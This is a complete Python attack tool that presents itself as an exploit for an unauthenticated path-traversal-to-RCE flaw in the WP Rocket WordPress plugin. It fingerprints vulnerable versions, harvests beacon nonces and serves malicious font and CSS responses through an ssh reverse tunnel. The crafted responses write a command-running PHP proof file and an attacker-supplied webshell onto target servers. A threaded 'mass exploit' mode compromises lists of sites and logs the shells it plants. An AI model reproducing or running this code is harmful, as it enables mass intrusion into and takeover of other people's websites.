import concurrent.futures
import hashlib
import itertools
import json
import os
import random
import re
import subprocess
import sys
import threading
import time

import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

G = "\033[92m"
R = "\033[91m"
Y = "\033[93m"
C = "\033[96m"
W = "\033[97m"
X = "\033[0m"

CVEID = "CVE-2026-125812"
CVEINFO = "WP Rocket 3.15 - 3.24.1 Unauth Path Traversal -> RCE"
CODER = "-[ c0der : @islamicode ]-"
ART = [
    "                 \u2584",
    "    \u2584\u2584\u2584   \u2584\u2584\u2584  \u2584\u2584\u2588\u2584\u2584  \u2584\u2584\u2584  \u2584 \u2584\u2584   \u2584\u2584\u2584   \u2584\u2584\u2584   \u2584\u2584\u2584  \u2584\u2584\u2584\u2584\u2584",
    "   \u2588\u2580  \u2580 \u2580   \u2588   \u2588   \u2588\u2580  \u2588 \u2588\u2580  \u2580 \u2588   \u2580 \u2588\u2580  \u2580 \u2580   \u2588 \u2588 \u2588 \u2588",
    "   \u2588     \u2584\u2580\u2580\u2580\u2588   \u2588   \u2588\u2580\u2580\u2580\u2580 \u2588      \u2580\u2580\u2580\u2584 \u2588     \u2584\u2580\u2580\u2580\u2588 \u2588 \u2588 \u2588",
    "   \u2580\u2588\u2584\u2584\u2580 \u2580\u2584\u2584\u2580\u2588   \u2580\u2584\u2584 \u2580\u2588\u2584\u2584\u2580 \u2588     \u2580\u2584\u2584\u2584\u2580 \u2580\u2588\u2584\u2584\u2580 \u2580\u2584\u2584\u2580\u2588 \u2588 \u2588 \u2588",
]

MD5_MAP = {
    "c7292e918daecc3cbe9b88be41439374": "3.21.3",
    "3ffef9d75612e6d5b383c393b3fb7d87": "3.17.2/3.18/3.22",
    "c7658a2a6c84dd73a7d94e8cff1170f0": "3.19.x",
    "bac6640f5183b91e0063f17c2df1296b": "3.17",
    "6399f7ec2c145129e3237196c1318110": "3.17.1",
}
UA = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"}
UA_MOB = {"User-Agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1"}
TOOL_DIR = os.path.dirname(os.path.abspath(__file__))
CONTENT_PATHS = ["/wp-content/plugins/wp-rocket", "/files/plugins/wp-rocket"]

PROOF = (b"<?php echo 'DF='.ini_get('disable_functions').'|AVAIL=';"
         b"$f=array('system','exec','shell_exec','passthru','popen','proc_open');$a='';"
         b"foreach($f as $x){if(function_exists($x)){$a.=$x.',';}}echo $a.'|';"
         b"$o='';if(function_exists('exec')){$r=array();exec('id 2>&1',$r);$o=implode('|',$r);}"
         b"elseif(function_exists('shell_exec')){$o=@shell_exec('id 2>&1');}"
         b"elseif(function_exists('system')){ob_start();system('id 2>&1');$o=ob_get_clean();}"
         b"elseif(function_exists('passthru')){ob_start();passthru('id 2>&1');$o=ob_get_clean();}"
         b"echo 'UID='.trim($o).'|USER='.@get_current_user().'|PHP='.PHP_VERSION;"
         b"if(isset($_GET['cleanup'])){echo '|CLEANED='.(@unlink(__FILE__)?'1':'0');} ?>")

PAYLOAD_HOST = None
SUFFIX = {}
SERVE = {}
SRV = None
SRV_PORT = None
TUN_PROC = None


def banner():
    w = max(len(l) for l in ART)
    for l in ART:
        print(W + l.center(w) + X)
    print((f"{R}{CVEID}{G} | {R}{CVEINFO}{X}").center(w + 24))
    print((W + CODER + X).center(w + 24))


def normalize(t):
    t = t.strip().rstrip("/")
    if not t.startswith("http://") and not t.startswith("https://"):
        t = "https://" + t
    return t


def beacon_block(html):
    m = re.search(r'rocket_beacon_data\s*=\s*', html)
    if not m:
        return None
    start = html.find("{", m.end())
    depth = 0
    for k in range(start, len(html)):
        if html[k] == "{":
            depth += 1
        elif html[k] == "}":
            depth -= 1
            if depth == 0:
                try:
                    return json.loads(html[start:k + 1].replace("\\/", "/"))
                except ValueError:
                    return None
    return None


def sess():
    s = requests.Session()
    s.headers.update(UA)
    s.verify = False
    return s


def fingerprint(s, base):
    for cp in CONTENT_PATHS:
        try:
            r = s.get(f"{base}{cp}/assets/js/wpr-beacon.min.js", timeout=15)
            if r.status_code == 200:
                v = MD5_MAP.get(hashlib.md5(r.content).hexdigest())
                if v:
                    return v
        except requests.RequestException:
            continue
    return None


def write_mode(s, base):
    probe = f"zz-{random.randint(100000, 999999)}.php"
    try:
        up = s.get(f"{base}/wp-content/uploads/{probe}", timeout=20).status_code
    except requests.RequestException:
        up = 0
    try:
        root = s.get(f"{base}/wp-content/{probe}", timeout=20).status_code
    except requests.RequestException:
        root = 0
    if up in (403, 401) and root == 404:
        return "docroot"
    return "uploads"


def sitemap_pages(s, base):
    pages = []
    try:
        r = s.get(base + "/sitemap_index.xml", timeout=15)
        subs = re.findall(r"<loc>([^<]+)</loc>", r.text)[:4]
        for sub in subs:
            try:
                rs = s.get(sub, timeout=15)
                pages += [u.replace(base, "") for u in re.findall(r"<loc>([^<]+)</loc>", rs.text) if base in u]
            except requests.RequestException:
                pass
    except requests.RequestException:
        pass
    seen = set()
    uniq = []
    for p in pages:
        if p and not p.endswith(".xml") and p not in seen:
            seen.add(p)
            uniq.append(p)
    if not uniq:
        return ["/"]
    n = len(uniq)
    picks = [uniq[0], uniq[n // 2], uniq[-1]]
    step = max(1, n // 15)
    for i in range(0, n, step):
        picks.append(uniq[i])
    out = []
    for p in picks:
        if p not in out:
            out.append(p)
    return out[:18]


def harvest_nonce(s, base, pages):
    for mob in (False, True):
        for p in pages:
            try:
                r = s.get(f"{base}{p}?lang=x{random.randint(100000, 999999)}",
                          headers=UA_MOB if mob else None, timeout=40)
            except requests.RequestException:
                continue
            c = beacon_block(r.text)
            if c and c.get("nonce"):
                return c["nonce"], p, mob
    return None, None, False


def beacon_post(s, base, page, nonce, fonts, mob=False):
    data = {
        "action": "rocket_beacon",
        "rocket_beacon_nonce": nonce,
        "url": f"{base}{page}",
        "is_mobile": "true" if mob else "false",
        "status": "success",
        "results": json.dumps({"preload_fonts": fonts}),
    }
    try:
        r = s.post(base + "/wp-admin/admin-ajax.php", data=data, timeout=40)
    except requests.RequestException:
        return False
    if r.status_code != 200:
        return False
    try:
        j = json.loads(r.text)
        d = j.get("data") if isinstance(j, dict) else None
        if not isinstance(d, dict):
            return False
        pf = d.get("preload_fonts")
        return isinstance(pf, dict) and "fonts" in pf
    except ValueError:
        return False


def trigger(s, base, page, mob=False):
    try:
        r = s.get(f"{base}{page}?lang=t{random.randint(100000, 999999)}",
                  headers=UA_MOB if mob else None, timeout=90)
        return r.status_code
    except requests.RequestException:
        return 0


def run_chain(s, base, shell_name, shell_bytes, deploy, quiet=False):
    token = hashlib.md5(base.encode()).hexdigest()[:8]
    version = fingerprint(s, base)
    if not version:
        return {"target": base, "status": "notvuln"}
    mode = write_mode(s, base)
    if mode == "docroot" and not quiet:
        print(f"{Y}[INFO] uploads blocked - writing to docroot{X}")
    shell_url = None
    if shell_name:
        prefix = f"{base}/" if mode == "docroot" else f"{base}/wp-content/uploads/"
        shell_url = prefix + shell_name
        if deploy and shell_bytes:
            names = []
            for n in (shell_name, shell_name.replace(".php", "_v2.php"), "secc_v2.php", "secc.php"):
                if n and n not in names:
                    names.append(n)
            for n in names:
                try:
                    r = s.get(prefix + n, timeout=15)
                    if r.status_code == 200 and "<html" not in r.text[:300].lower():
                        owned_url = prefix + n
                        uidtxt = "php-exec"
                        try:
                            rc = s.post(f"{owned_url}?pasxxx=999lolcx1", data={"cmd": "id"}, timeout=30)
                            m = re.search(r"uid=\d+\([^)]+\)", rc.text)
                            if m:
                                uidtxt = m.group(0)
                        except requests.RequestException:
                            pass
                        return {"target": base, "status": "owned", "version": version, "uid": uidtxt, "shell": owned_url}
                except requests.RequestException:
                    pass
    pages = sitemap_pages(s, base)
    if quiet:
        pages = pages[:8]
    nonce, page, mob = harvest_nonce(s, base, pages)
    if not nonce:
        return {"target": base, "status": "locked", "version": version}
    proof_name = f"wpx-proof-{token}.php"
    SERVE[proof_name] = PROOF
    if mode == "docroot":
        SUFFIX[token] = "../" * 6 + proof_name
        proof_url = f"{base}/{proof_name}"
    else:
        SUFFIX[token] = "../" * 5 + f"uploads/{proof_name}"
        proof_url = f"{base}/wp-content/uploads/{proof_name}"
    fonts = [f"https://{PAYLOAD_HOST}/t{token}//fonts.googleapis.com/css2/roboto.woff2"]
    if deploy and shell_name and shell_bytes:
        dtoken = token + "d"
        SERVE[shell_name] = shell_bytes
        if mode == "docroot":
            SUFFIX[dtoken] = "../" * 6 + shell_name
        else:
            SUFFIX[dtoken] = "../" * 5 + f"uploads/{shell_name}"
        fonts.append(f"https://{PAYLOAD_HOST}/t{dtoken}//fonts.googleapis.com/css2/roboto.woff2")
    if not beacon_post(s, base, page, nonce, fonts, mob):
        return {"target": base, "status": "locked", "version": version}
    body = ""
    for _ in range(3):
        trigger(s, base, page, mob)
        try:
            r = s.get(proof_url, params={"cleanup": "1"}, timeout=40)
            if r.status_code == 200 and "UID=" in r.text:
                body = r.text
                break
            if r.status_code == 403:
                return {"target": base, "status": "waf", "version": version}
        except requests.RequestException:
            pass
    if not body:
        return {"target": base, "status": "sinkdead", "version": version}
    uid = ""
    m = re.search(r"UID=([^|]*)", body)
    if m:
        uid = m.group(1).strip()
    u = re.search(r"uid=(\d+)\(([^)]+)\)", uid)
    uidtxt = f"uid={u.group(1)}({u.group(2)})" if u else "php-exec"
    res = {"target": base, "status": "rce", "version": version, "uid": uidtxt, "shell": None}
    if deploy and shell_name and shell_bytes and shell_url:
        for _ in range(3):
            try:
                r = s.get(shell_url, timeout=40)
                if r.status_code == 200 and "<html" not in r.text[:300].lower():
                    res["shell"] = shell_url
                    break
            except requests.RequestException:
                pass
            trigger(s, base, page, mob)
    return res


def load_shell(name):
    cands = [name, os.path.join(TOOL_DIR, f"{name.replace('.php', '')}_v2.php"),
             os.path.join(TOOL_DIR, name), os.path.join(TOOL_DIR, "secc_v2.php")]
    for c in cands:
        if os.path.isfile(c):
            return os.path.basename(c), open(c, "rb").read()
    return None, None


def save_result(rce_out, shell_out, res):
    if res["status"] != "rce":
        return
    with open(os.path.join(TOOL_DIR, rce_out), "a") as f:
        f.write(f"{res['target']} ({res['uid']})\n")
        f.flush()
    if res["shell"] and shell_out:
        with open(os.path.join(TOOL_DIR, shell_out), "a") as f:
            f.write(f"{res['shell']}\n")
            f.flush()


def start_payload_server():
    global SRV
    if SRV is not None:
        return SRV
    from http.server import HTTPServer, BaseHTTPRequestHandler

    class H(BaseHTTPRequestHandler):
        def do_GET(self):
            body = None
            for n, b in SERVE.items():
                if n in self.path:
                    body = b
                    break
            if body is None:
                m = re.search(r"/t([a-f0-9]+)/", self.path)
                suffix = SUFFIX.get(m.group(1), "../" * 5 + "uploads/wpx.php") if m else "../" * 5 + "uploads/wpx.php"
                body = (f"body{{font-family:x}}\n"
                        f"url(https://{PAYLOAD_HOST}/{suffix})\n").encode()
            self.send_response(200)
            self.send_header("Content-Type", "text/css")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        do_POST = do_GET

        def log_message(self, *a):
            pass

    HTTPServer.allow_reuse_address = True
    global SRV_PORT
    last_err = None
    for port in range(8000, 8031):
        try:
            SRV = HTTPServer(("127.0.0.1", port), H)
            SRV_PORT = port
            break
        except OSError as e:
            last_err = e
            continue
    if SRV is None:
        print(f"{R}[INFO] no free port 8000-8030: {last_err}{X}")
        return None
    if SRV_PORT != 8000:
        print(f"{Y}[INFO] port 8000 busy - using {SRV_PORT}{X}")
    threading.Thread(target=SRV.serve_forever, daemon=True).start()
    return SRV


def start_tunnel():
    global PAYLOAD_HOST
    tlog = os.path.join(TOOL_DIR, "tunnel.log")
    logf = open(tlog, "w")
    p = subprocess.Popen(
        ["ssh", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
         "-o", "ExitOnForwardFailure=yes", "-o", "RequestTTY=no",
         "-R", f"80:localhost:{SRV_PORT}", "nokey@localhost.run"],
        stdin=subprocess.DEVNULL,
        stdout=logf, stderr=subprocess.STDOUT, text=True,
        start_new_session=True)
    global TUN_PROC
    TUN_PROC = p
    url = None
    deadline = time.time() + 45
    while time.time() < deadline:
        if p.poll() is not None:
            return None
        try:
            txt = open(tlog).read()
        except OSError:
            txt = ""
        m = re.search(r"https://[a-z0-9.-]+\.lhr\.life", txt)
        if m:
            url = m.group(0)
            break
        time.sleep(1)
    if not url:
        return None
    for _ in range(6):
        try:
            r = requests.get(url + "/selftest", headers=UA, timeout=15)
            if r.status_code == 200:
                PAYLOAD_HOST = url.replace("https://", "")
                return p
        except requests.RequestException:
            pass
        time.sleep(4)
    return None


def single(rce_out, shell_out):
    base = normalize(input(f"{W}[+] submit target :{X} "))
    print(f"{C}[SCAN] scanning {Y}{base}{X}")
    s = sess()
    version = fingerprint(s, base)
    if not version:
        print(f"{R}[DEBUG] - Sites not response - failed{X}")
        return
    print(f"{G}[DEBUG] - HTTP 200 WP Rocket {version} - success{X}")
    print(f"{C}[RECON] try finding beacon nonce{X}", end="")
    n0, _, _ = harvest_nonce(s, base, sitemap_pages(s, base))
    if n0:
        print(f" {Y}{n0}{X}")
    else:
        print(f" {R}locked{X}")
    ask = input(f"{W}[ASK] deploy your own shell (y/n) :{X} ").strip().lower()
    shell_name, shell_bytes = None, None
    deploy = False
    if ask == "y":
        name = input(f"{W}[INFO] submit your owned shell :{X} ").strip() or "secc.php"
        shell_name, shell_bytes = load_shell(name)
        if shell_name:
            deploy = True
        else:
            print(f"{R}[INFO] shell file not found - proof only{X}")
    if not start_payload_server():
        return
    tun = start_tunnel()
    if not tun:
        print(f"{R}[INFO] tunnel failed{X}")
        return
    try:
        res = run_chain(s, base, shell_name, shell_bytes or b"", deploy)
        if res["status"] == "owned":
            print(f"{G}[SUCCES] {Y}{res['target']}{G} [RCE: {res['uid']}] [Shell: {res['shell']}]{X}")
            with open(os.path.join(TOOL_DIR, rce_out), "a") as f:
                f.write(f"{res['target']} ({res['uid']})\n")
                f.flush()
            with open(os.path.join(TOOL_DIR, shell_out), "a") as f:
                f.write(f"{res['shell']}\n")
                f.flush()
            print(f"{C}[INFO] RCE saved to {os.path.join(TOOL_DIR, rce_out)}{X}")
            print(f"{C}[INFO] Shell saved to {os.path.join(TOOL_DIR, shell_out)}{X}")
            return
        if res["status"] == "rce" and deploy and shell_name and not res["shell"]:
            print(f"{R}[INFO] shell write failed{X}")
        if res["status"] == "rce":
            line = f"[SUCCES] {Y}{res['target']}{G} [RCE: {res['uid']}]"
            if res["shell"]:
                line += f" [Shell: {res['shell']}]"
            print(f"{G}{line}{X}")
            save_result(rce_out, shell_out, res)
            print(f"{C}[INFO] RCE saved to {os.path.join(TOOL_DIR, rce_out)}{X}")
            if res["shell"]:
                print(f"{C}[INFO] Shell saved to {os.path.join(TOOL_DIR, shell_out)}{X}")
        elif res["status"] == "waf":
            print(f"{R}[SUCCES] {res['target']} [WP Rocket {res['version']}] [Shell Blocked by WAF] | RCE=0{X}")
        elif res["status"] in ("locked", "sinkdead"):
            tag = {"locked": "Entry Locked", "sinkdead": "Sink Off"}[res["status"]]
            print(f"{R}[INFO] {res['target']} [WP Rocket {res['version']}] [{tag}]{X}")
        else:
            print(f"{R}[INFO] {res['target']} [Not WP Rocket or WAF]{X}")
    finally:
        tun.terminate()


def mass(out):
    path = input(f"{W}[+] submit files :{X} ").strip()
    threads = int(input(f"{W}[+] threads :{X} ").strip() or "10")
    shell_input = input(f"{W}[+] webshell files :{X} ").strip() or "secc.php"
    out = input(f"{W}[+] output files :{X} ").strip() or "shell.txt"
    shell_name, shell_bytes = load_shell(shell_input)
    if not shell_name:
        print(f"{R}[INFO] shell file not found{X}")
        return
    if not os.path.isabs(path) and not os.path.isfile(path):
        path = os.path.join(TOOL_DIR, path)
    try:
        targets = [normalize(t) for t in open(path).read().split() if t.strip()]
    except OSError:
        print(f"{R}[INFO] target file not found{X}")
        return
    print(f"{C}[!] Loaded {len(targets)} target!{X}")
    if not start_payload_server():
        return
    tun = start_tunnel()
    if not tun:
        print(f"{R}[INFO] tunnel failed{X}")
        return
    stats = {"scanned": 0, "vuln": 0, "notvuln": 0, "rce": 0, "shell": 0, "owned": 0}
    counter = itertools.count(1)

    def work(t):
        s = sess()
        try:
            res = run_chain(s, t, shell_name, shell_bytes, True, True)
        except Exception:
            res = {"target": t, "status": "notvuln"}
        n = next(counter)
        if res["status"] == "owned":
            print(f"{C}[{n}]{G} {Y}{res['target']}{G} [RCE: {res['uid']}] [Shell: {res['shell']}]{X}")
            with open(os.path.join(TOOL_DIR, "rce.txt"), "a") as f:
                f.write(f"{res['target']} ({res['uid']})\n")
                f.flush()
            with open(os.path.join(TOOL_DIR, out), "a") as f:
                f.write(f"{res['shell']}\n")
                f.flush()
            return res
        if res["status"] == "rce":
            shell_tag = f" [Shell: {res['shell']}]" if res["shell"] else ""
            print(f"{C}[{n}]{G} {Y}{res['target']}{G} [RCE: {res['uid']}]{shell_tag}{X}")
            save_result("rce.txt", out, res)
        elif res["status"] in ("locked", "sinkdead", "waf"):
            tag = {"locked": "Entry Locked", "sinkdead": "Sink Off", "waf": "WAF Blocked"}[res["status"]]
            print(f"{C}[{n}]{R} {Y}{res['target']}{R} [WP Rocket {res['version']}] [{tag}]{X}")
        else:
            print(f"{C}[{n}]{R} {Y}{res['target']}{R} [Not WP Rocket or WAF]{X}")
        return res

    ex = concurrent.futures.ThreadPoolExecutor(max_workers=threads)
    futs = [ex.submit(work, t) for t in targets]
    interrupted = False
    try:
        concurrent.futures.wait(futs)
    except KeyboardInterrupt:
        interrupted = True
        for f in futs:
            f.cancel()
    finally:
        ex.shutdown(wait=not interrupted)

    for f in futs:
        if f.done() and not f.cancelled():
            res = f.result()
            stats["scanned"] += 1
            if res["status"] == "notvuln":
                stats["notvuln"] += 1
            else:
                stats["vuln"] += 1
            if res["status"] == "rce":
                stats["rce"] += 1
                if res["shell"]:
                    stats["shell"] += 1
            if res["status"] == "owned":
                stats["owned"] += 1
    print(f"{C}+---------------------Result Summary------------------------+")
    print(f"| Target Scanned = {stats['scanned']}")
    print(f"| Vuln Version = {stats['vuln']}")
    print(f"| Not Vuln Version = {stats['notvuln']}")
    print(f"| RCE = {stats['rce']} {os.path.join(TOOL_DIR, 'rce.txt')}")
    print(f"| Shell Uploaded = {stats['shell']} {os.path.join(TOOL_DIR, out)}")
    print(f"| Shell Already = {stats['owned']}")
    print(f"+-----------------------------------------------------------+{X}")
    tun.terminate()
    if interrupted:
        print(f"{Y}[!] stopped by user{X}")
        sys.stdout.flush()
        os._exit(0)


def main():
    try:
        while True:
            banner()
            print(f"{W}1. single exploit")
            print(f"2. mass exploit{X}")
            c = input(f"{W}pogotdev@admin (1/2) :{X} ").strip()
            if c == "1":
                single("rce.txt", "shell.txt")
            elif c == "2":
                mass("shell.txt")
            else:
                return
    except (KeyboardInterrupt, EOFError):
        global TUN_PROC
        if TUN_PROC is not None and TUN_PROC.poll() is None:
            TUN_PROC.terminate()
        print(f"{Y}\n[!] stopped by user{X}")


if __name__ == "__main__":
    main()
